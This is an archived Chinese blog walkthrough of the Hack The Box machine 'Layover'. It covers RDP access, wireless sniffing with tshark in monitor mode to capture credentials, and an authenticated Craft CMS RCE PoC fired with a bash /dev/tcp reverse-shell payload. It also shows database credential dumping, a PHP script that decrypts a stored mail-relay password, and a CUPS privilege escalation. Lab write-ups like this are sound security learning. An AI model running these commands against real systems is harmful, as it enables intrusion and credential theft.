---
title: HTB Layover
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/10/24/htb-layover
published_at: '2026-10-24'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: HTB Layover Machine Information As is co…
license: 版权归原作者所有
content_hash: sha256:d935bcbee05f95e88fb299c9f582d65f4febf895c4adc8e90dcbd620ec3b4a5a
---

> **原文标题**：HTB Layover
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/10/24/htb-layover>
> **发布日期**：2026-10-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年10月24日2026年10月24日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# HTB **Layover**

#### Machine Information

As is common in real life pentests, you will start the Layover box with credentials for the following account **contractor** / **Contractor2026!**

## 信息收集

```bash
sudo nmap --min-rate 1000 -p- -Pn 10.129.247.82

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap --min-rate 10000 -p- -Pn 10.129.247.82
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-15 21:01 -0400
Warning: 10.129.247.82 giving up on port because retransmission cap hit (10).
Nmap scan report for 10.129.247.82
Host is up (0.33s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
3389/tcp open  ms-wbt-server

Nmap done: 1 IP address (1 host up) scanned in 38.74 seconds
```

22和一个陌生的3389

我们来看看ms-wbt-server：

**ms-wbt-server** 是 Windows 系统中用于支持远程桌面协议（RDP）的服务，通常运行在默认的 3389 端口上。它允许用户通过远程桌面连接到服务器或计算机，广泛用于远程管理和访问

**ms-wbt-server 是 IANA 给 Windows RDP（远程桌面协议）服务注册的标准服务名，对应默认 TCP 3389 端口**Internet A…。

> WBT = Windows-Based Terminal（Windows 终端），早年叫终端服务，现在叫远程桌面服务（TermService）。

当你执行 `netstat`、`nmap` 端口扫描时，看到 `3389/tcp ms-wbt-server`，意思就是：**这台机器开启了 Windows 远程桌面监听**，客户端可以用 `mstsc.exe` 远程连接这台 Windows。

详细信息扫描：

```bash
 sudo nmap -sT -sC -sV -O -p22,3389,9001 -Pn 10.129.247.82

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sT -sC -sV -O -p22,3389,9001 -Pn 10.129.247.82
Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-15 21:06 -0400
Nmap scan report for 10.129.247.82
Host is up (0.54s latency).

PORT     STATE  SERVICE       VERSION
22/tcp   open   ssh           OpenSSH 9.6p1 Ubuntu 3ubuntu13.19 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
3389/tcp open   ms-wbt-server Microsoft Terminal Service
9001/tcp closed tor-orport
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 2 hops
Service Info: OSs: Linux, Windows; CPE: cpe:/o:linux:linux_kernel, cpe:/o:microsoft:windows

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 45.19 seconds
```

得知这是一台linux机器，3389上运行着Microsoft Terminal Service

看看UDP：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sU --top-ports 100 -Pn 10.129.247.82
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-15 21:07 -0400
Nmap scan report for 10.129.247.82
Host is up (0.26s latency).
Not shown: 99 closed udp ports (port-unreach)
PORT   STATE         SERVICE
68/udp open|filtered dhcpc

Nmap done: 1 IP address (1 host up) scanned in 137.22 seconds
```

UDP只有获取ip,dns,mac地址的服务DHCP

那么接下来肯定要从3389入手

使用nmap 的漏洞脚本进行扫描:

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ nmap -p3389 --script "rdp-ntlm-info,rdp-enum-encryption,rdp-vuln-ms12-020" 10.129.247.82

Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-15 21:38 -0400
Nmap scan report for 10.129.247.82
Host is up (0.51s latency).

PORT     STATE SERVICE
3389/tcp open  ms-wbt-server
| rdp-enum-encryption:
|   Security layer
|     CredSSP (NLA): SUCCESS
|     CredSSP with Early User Auth: SUCCESS
|     Native RDP: SUCCESS
|     RDSTLS: SUCCESS
|     SSL: SUCCESS
|   RDP Encryption level: High
|     128-bit RC4: SUCCESS
|_  RDP Protocol Version:  RDP 5.x, 6.x, 7.x, or 8.x server

Nmap done: 1 IP address (1 host up) scanned in 33.13 seconds
```

rdp-vuln-ms12-020代表代表**目标不存在 MS12-020 漏洞（CVE-2012-0002，RDP 远程代码执行 / 拒绝服务漏洞）**，脚本检测后确认安全，所以没有回显。

#### 加密级别

- **RDP Encryption level: High**：RDP 加密级别设为 “高”，强制使用强加密算法。
- **128-bit RC4: SUCCESS**：支持 128 位 RC4 对称加密，这是 RDP 传统加密算法，属于较弱的加密标准。

#### 安全层（Security layer）

- **CredSSP (NLA): SUCCESS** 目标已开启**网络级别身份验证（NLA）**，这是 Windows RDP 的默认安全机制：客户端在建立完整 RDP 会话前，必须先完成 Windows 账号密码认证，是抵御未授权访问的核心防护。
- **CredSSP with Early User Auth: SUCCESS** 支持 CredSSP 的早期用户认证扩展，允许在会话建立前提前完成用户身份校验。
- **Native RDP: SUCCESS** 兼容原生 RDP 安全层（RDP 自带的传统加密模式，无需 NLA）；但由于 NLA 已开启，默认优先走 CredSSP 流程。
- **RDSTLS: SUCCESS** 支持基于标准 TLS 的 RDP 加密（RDP over TLS），安全性高于原生 RDP 加密。
- **SSL: SUCCESS** 兼容旧版 SSL/TLS 加密，用于适配低版本 RDP 客户端。

那就用 **contractor** / **Contractor2026!**凭据来登录吧

```bash
xfreerdp /u:contractor /p:'Contractor2026!' /v:10.129.75.32 /cert:ignore
10.129.74.182
10.129.75.32
```

![image-20261016095805991](./images/02.webp)

![image-20261016095932088](./images/03.webp)

权限似乎很高,而且可以直接root

![image-20261016100248587](./images/04.webp)

没有我们想要的信息,说明这一台只是中间人.

查看一下内网的tcp服务

```bash
sudo ss -lnt
State      Recv-Q Send-Q Local Address:Port     Peer Address:Port
LISTEN     0      4096   127.0.0.53%lo:53       0.0.0.0:*        # systemd-resolved DNS，仅本机lo网卡
LISTEN     0      4096   0.0.0.0:22             0.0.0.0:*        # SSH，IPv4 全网监听
LISTEN     0      4096   127.0.0.54:53          0.0.0.0:*        # 另一本地DNS解析
LISTEN     0      2      *:3389                 *:*              # 3389 远程桌面（RDP），IPv4 对外开放
LISTEN     0      4096   [::]:22                [::]:*           # SSH，IPv6 全网监听
LISTEN     0      2      [::1]:3350             [::]:*           # 3350，仅IPv6本地回环监听，外部不可访问
```

![image-20261018100358372](./images/01.webp)

从端口来看,没有什么攻击面

我打开了内置的浏览器:

![image-20261018104400064](./images/05.webp)

wifi.international.htb

http://portal.international.htb/miles/

http://portal.international.htb

查看网卡:

```bash
root@airside-ws01:/home/contractor/Desktop# ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host
       valid_lft forever preferred_lft forever
6: wlan2: <NO-CARRIER,BROADCAST,MULTICAST,UP> mtu 1500 qdisc noqueue state DOWN group default qlen 1000
    link/ether 02:00:00:00:02:00 brd ff:ff:ff:ff:ff:ff
7: wlan3: <NO-CARRIER,BROADCAST,MULTICAST,UP> mtu 1500 qdisc noqueue state DOWN group default qlen 1000
    link/ether 02:00:00:00:03:00 brd ff:ff:ff:ff:ff:ff
10: eth0@if11: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default qlen 1000
    link/ether 00:16:3e:83:ea:41 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 10.159.143.45/24 metric 100 brd 10.159.143.255 scope global dynamic eth0
       valid_lft 2990sec preferred_lft 2990sec
    inet6 fd42:3ff5:6554:20e5:216:3eff:fe83:ea41/64 scope global mngtmpaddr noprefixroute
       valid_lft forever preferred_lft forever
    inet6 fe80::216:3eff:fe83:ea41/64 scope link
       valid_lft forever preferred_lft forever
```

脸上虚拟wifi:

![image-20261018203943620](./images/06.webp)

可以正常访问:

![image-20261018204045708](./images/07.webp)

机场门户没有给我么们重要信息,我在翻找dpkg的时候发现竟然安装了wireshark:

![image-20261018205546454](./images/08.webp)

这台机器无法连接外网,也就是无法上网,nmap下载失败,于是查看本机安装了什么软件,看到了熟悉的wireashrk.

前面提到我们有两个网卡,wlan2,wlan3:

![image-20261018205723083](./images/09.webp)

其中wan2是给我们分配了ip地址的,意味着我们正常连接这张网卡,我们可以尝试截取这个网卡的流量:

```bashj
tshark -i wlan2 -w wan2.pcapng
```

```bash
sudo su
ip link set wlan3 down
iw dev wlan3 set type monitor
ip link set wlan3 up
iw dev wlan3 set channel 6
tshark -i wlan3 -a duration:120 -w capture.pcap
```

提取http object:

![image-20261021103952489](./images/10.webp)

```bash
username=jenny
password=Fl1ghtDeck2026!
```

![image-20261021104307699](./images/11.webp)

这是登录进来的后台

页面报错的时候暴露了icon

![image-20261021105155956](./images/12.webp)

这个是 **Craft CMS**,这个 404 页面是 Craft CMS 的默认报错样式

![image-20261021105746620](./images/13.webp)

jenny/Fl1ghtDeck2026!我们拿这个凭据进入了后台:

![image-20261021110143260](./images/14.webp)

版本是Craft CMS solo 5.9.8

https://github.com/advisories/GHSA-fp5j-j7j4-mcxc

cve-2026-31857

打不通，再看看

Craft CMS solo 5.9.8 cve

![image-20261021201842237](./images/15.webp)

[4xura/CVE-2026-44011-craftcms-auth-rce: The PoC of CVE-2026-44011: Craft CMS RCE with an authenticated user.](https://github.com/4xura/CVE-2026-44011-craftcms-auth-rce/tree/main)

尝试一下：

![image-20261021202214485](./images/16.webp)

成功，反弹shell:

```bash
wlan2  10.13.37.182/24   ← 和目标 10.13.37.10 同网段，唯一可达
eth0   10.159.143.45/24  ← 你 SSH 进来的管理地址，目标到不了
```

因而反弹地址是wlan的ip:

```bash
python3 poc.py -b 'http://portal.international.htb/' -u 'jenny' -p 'Fl1ghtDeck2026!' \
  -c "bash -c 'bash -i >& /dev/tcp/10.13.37.182/4444 0>&1'"
```

查看.env

![image-20261022095358855](./images/17.webp)

ls -la /home

![image-20261022095501800](./images/18.webp)

我们尝试连接上数据库：

```bash
mysql -h 127.0.0.1 -u craftuser -p'CraftDB_pw_2026' craft
```

![image-20261023091926121](./images/19.webp)

看看users里面有什么

![image-20261023092214045](./images/20.webp)

我们感兴趣的是user和admin和password:

![image-20261023092406262](./images/21.webp)

数据已经整理成表格如下：

| admin | username | password | email |
| --- | --- | --- | --- |
| 1 | admin | `$2y$13$ZdTZwteklJx2.z6sEY35pehui0sB28y3sGJTNozu.xTpYRe4MCGg2` | [[email protected]](/cdn-cgi/l/email-protection#4120252c282f012935236c282f3524332f2035282e2f202d6f293523) |
| 0 | jenny | `$2y$13$abHJk/QQLb8BE4L2pkbBlebjEeWCMvFAfwguN2d7rDHZnnHJWvG7q` | [[email protected]](/cdn-cgi/l/email-protection#b8d2ddd6d6c196dbcad9cfded7cadcf8d0ccda95d1d6ccddcad6d9ccd1d7d6d9d496d0ccda) |

两条哈希都是 **bcrypt，cost=13**（`$2y$13$`）。由于 jenny 的明文已经知道，也就是 PoC 登录使用的 `Fl1ghtDeck2026!`，因此可以拿这条哈希来验证。

破解一下admin的hash：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ hashid -m '$2y$13$ZdTZwteklJx2.z6sEY35pehui0sB28y3sGJTNozu.xTpYRe4MCGg2'
Analyzing '$2y$13$ZdTZwteklJx2.z6sEY35pehui0sB28y3sGJTNozu.xTpYRe4MCGg2'
[+] Blowfish(OpenBSD) [Hashcat Mode: 3200]
[+] Woltlab Burning Board 4.x
[+] bcrypt [Hashcat Mode: 3200]
hashcat -m 3200 hash.txt /usr/share/wordlist/rockyou.txt
```

或者直接用john:

![image-20261023093137229](./images/22.webp)

$2y$13$ZdTZwteklJx2.z6sEY35pehui0sB28y3sGJTNozu.xTpYRe4MCGg2

![image-20261023094757171](./images/23.webp)

看来这不是入手点。

![image-20261023095448467](./images/24.webp)

`CRAFT_SECURITY_KEY`

Craft 用它做 HMAC/AES（`Security::hashData`、`encryptByKey`），用于签 cookie、签名 URL、加密存入数据库的数据。拿到它以及数据库写权限后，可以伪造签名 cookie、解密数据。`CraftSessionId` 是否带签名，取决于版本和配置；Craft 源码就在 `/var/www/portals/vendor`，可以直接查看 `hashData` 的实现

![image-20261023104710318](./images/25.webp)

db里面有craft cms的配置信息：

```bash
describe plugins
```

![image-20261023104919087](./images/26.webp)

![image-20261023151724216](./images/27.webp)

```bash
describe projectconfig
```

![image-20261023105201169](./images/28.webp)

![image-20261023151501230](./images/29.webp)

htbairways_settings

![image-20261023151000730](./images/30.webp)

我们看到了铭感信息：

![image-20261023151227454](./images/31.webp)

提取出来的信息如下：

| id | name | value |
| --- | --- | --- |
| 1 | `mailRelayPassword` | `u0E7QgbBeWhhPn1HajsFMDgOZDJhNzUwZTUyNGMxYjBlZDk0MGFkZWE5MmEyMzc0ZjhmmM4OGNiNTRiNDAzZTA2YWFjM2U5OWUyYWIzMGUprGNWlwqU0PL3Y0gahxRF5wvwsBHdA3Pf4+d1XnQ4I3W/cqDF7Pr/58qVfPoNl5w==` |
| 2 | `mailRelayHost` | `mail.htbairways.htb` |
| 3 | `mailRelayPort` | `587` |
| 4 | `mailRelayUser` | `aporter` |

aporter的邮件中继密码写在了数据库里。找到 `htbairways_settings` 表，里面有 aporter 的邮件密码，而且它是**加密**的，不是明文。

1. 它为什么加密？因为网站需要拿这个密码去登录邮件服务器，必须能还原；admin 的登录密码只需要“验证”，所以用哈希。
2. 网站自己会用那把总钥匙解密。你让它自己解：加载网站程序，调用 `decryptByKey()`，密文就变明文

而且解密出来的铭文很有可能就是该用户的登录密码，

```bash
$root = '/var/www/portal';          // 网站装在哪
require $root . '/bootstrap.php';   // 加载网站基础文件
$app = require ...'/console.php';   // 启动网站程序，拿到 $app
$cipher = $app->getDb()->...;       // 问网站要数据库里的密文
$app->getSecurity()->decryptByKey() // 让网站用它自己的钥匙解密
```

用下面的解密脚本即可获取密钥：

```bash
<?php

$root = '/var/www/portal';

require $root . '/bootstrap.php';

$app = require CRAFT_VENDOR_PATH . '/craftcms/cms/bootstrap/console.php';

$cipher = $app->getDb()
    ->createCommand(
        'SELECT value FROM htbairways_settings WHERE name = :name',
        [':name' => 'mailRelayPassword']
    )
    ->queryScalar();

if (!$cipher) {
    fwrite(STDERR, "no ciphertext\n");
    exit(1);
}

try {
    $password = $app->getSecurity()->decryptByKey(base64_decode($cipher));
    echo $password, PHP_EOL;
} catch (Throwable $e) {
    fwrite(STDERR, get_class($e) . ': ' . $e->getMessage() . PHP_EOL);
    exit(1);
}
```

```bash
Skyp0rt_Relay!26
```

![image-20261023164001134](./images/32.webp)

切换用户;

![image-20261023164133632](./images/33.webp)

查看权限：

![image-20261023164301609](./images/34.webp)

没得。

先拿flag:

```bash

```

![image-20261023164337199](./images/35.webp)

自动任务没有什么可以看的

![image-20261023164540167](./images/36.webp)

看看getcap:

![image-20261023164654108](./images/37.webp)

都是一些正常服务

看看内网端口：

```bash
ss -lntp
```

![image-20261023164754227](./images/38.webp)

631，53

直接用linpes:

![image-20261023214038327](./images/39.webp)

嗯，都打不进去。

![image-20261023223302183](./images/40.webp)

| 端口 | 服务 | 攻击面 |
| --- | --- | --- |
| `0.0.0.0:80` | Craft Web | 入口，已经打过（CVE） |
| `0.0.0.0:22` | SSH | aporter 已登录；看其他用户/密码复用 |
| `127.0.0.1:3306` | MariaDB | 本机；`.env` 凭据可连；查 `SHOW GRANTS`、`FILE` |
| `127.0.0.1:631` | CUPS | **本地提权重点**；看版本和 `cups-browsed` |
| `127.0.0.53/54:53` | systemd-resolved | 无攻击面 |

查看版本：

```bash
cups-config --version
```

![image-20261024110054127](./images/41.webp)

2.4.16

[predyy/CVE-2026-34990: CVE-2026-34990 minimal PoC. CUPS <= 2.4.16 local privesc.](https://github.com/predyy/CVE-2026-34990)

![image-20261024110314692](./images/42.webp)

okk!

![image-20261024110347260](./images/43.webp)

## 总结

考察tshark抓包，craftcms的基本了解，CVE的使用。

端口与服务识别

识别Linux机器上3389端口运行FreeRDP服务，分清Windows原生RDP与Linux平台RDP实现，读懂nmap的RDP脚本回显，识别NLA等RDP安全层配置。

流量嗅探抓包

在Linux中将无线网卡配置为监听模式，借助tshark抓取无线网络流量，从HTTP明文流量中提取表单提交的账号密码。

CMS安全（Craft CMS）

通过404报错识别Craft CMS，利用CVE‑2026‑44011认证后RCE获取Webshell，读取`.env`拿到数据库凭据；理解该CMS加密机制，用户密码为不可逆bcrypt哈希，第三方服务密码采用框架AES加密，调用`decryptByKey()`本机解密函数从数据库密文得到明文密码。

MySQL数据库操作

使用数据库账号登录MariaDB，查询用户表、业务配置表，区分不可逆哈希存储与可通过密钥解密的框架加密这两种密码存储模式。

Linux本地提权（CUPS漏洞）

发现本地631端口CUPS打印服务，使用`cups‑config --version`查询版本，借助CVE‑2026‑34990（CUPS <=2.4.16）实现普通用户到root的本地权限提升。

内网环境认知

分清eth0管理网卡与wlan2/wlan3业务无线网卡，反弹shell必须选用目标可连通网段的IP，网卡选择错误会造成反弹失败。

![image-20261024110435028](./images/44.webp)

[HTB Layover](https://grrchmy.cn/2026/10/24/htb-layover/)
<https://grrchmy.cn/2026/10/24/htb-layover/>

作者
:   清屿

发布于
:   2026年10月24日

更新于
:   2026年10月24日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#HTB](https://grrchmy.cn/tag/htb/)
